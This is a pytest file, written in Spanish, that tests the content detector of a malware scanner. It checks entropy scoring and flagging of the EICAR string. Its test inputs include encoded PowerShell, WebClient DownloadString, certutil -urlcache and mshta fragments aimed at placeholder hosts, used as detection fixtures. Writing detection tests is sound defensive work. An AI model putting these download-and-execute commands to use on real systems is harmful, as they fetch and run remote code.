import os

import pytest

from centinela.detectores.contenido import analizar_contenido, entropia


def eicar() -> bytes:
    # Construida por trozos para que ningún antivirus borre este archivo de test.
    trozos = [r"X5O!P%@AP[4\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*"]
    return "".join(trozos).encode()


def puntos(hallazgos, detector=None):
    return [h.puntos for h in hallazgos if detector is None or h.detector == detector]


def test_eicar():
    assert 100 in puntos(analizar_contenido("prueba.txt", eicar(), "texto"))


def test_entropia_limites():
    assert entropia(b"a" * 1000) == 0.0
    assert entropia(bytes(range(256)) * 8) == pytest.approx(8.0)
    assert entropia(b"") == 0.0


def test_exe_empaquetado():
    datos = b"MZ" + os.urandom(4096)
    assert 20 in puntos(analizar_contenido("a.exe", datos, "exe"), "entropia")


def test_texto_ofuscado():
    assert 15 in puntos(analizar_contenido("a.bin", os.urandom(4096), "desconocido"), "entropia")


def test_zip_alta_entropia_no_puntua():
    assert analizar_contenido("a.zip", b"PK" + os.urandom(4096), "zip") == []


def test_archivo_pequeno_no_puntua_entropia():
    assert puntos(analizar_contenido("a.exe", b"MZ" + os.urandom(500), "exe"), "entropia") == []


def test_powershell_codificado():
    assert 30 in puntos(analizar_contenido("a.bat", b"powershell -enc SQBFAFgA", "texto"))


def test_powershell_normal_no_es_codificado():
    assert analizar_contenido("a.bat", b"powershell -ExecutionPolicy Bypass", "texto") == []


def test_descarga():
    datos = b"(New-Object Net.WebClient).DownloadString('http://x')"
    assert 25 in puntos(analizar_contenido("a.ps1", datos, "texto"))


def test_base64_largo():
    assert 10 in puntos(analizar_contenido("a.txt", b"A1b2" * 60, "texto"))


def test_tope_cadenas():
    datos = (b"powershell -enc AAAA\nDownloadString\ncertutil -urlcache -f\n"
             b"mshta http://x\n" + b"QUJD" * 60)
    assert sum(puntos(analizar_contenido("a.txt", datos, "texto"), "cadenas")) == 50


def test_texto_limpio():
    assert analizar_contenido("a.txt", "Hola, esto es una carta normal.".encode(), "texto") == []
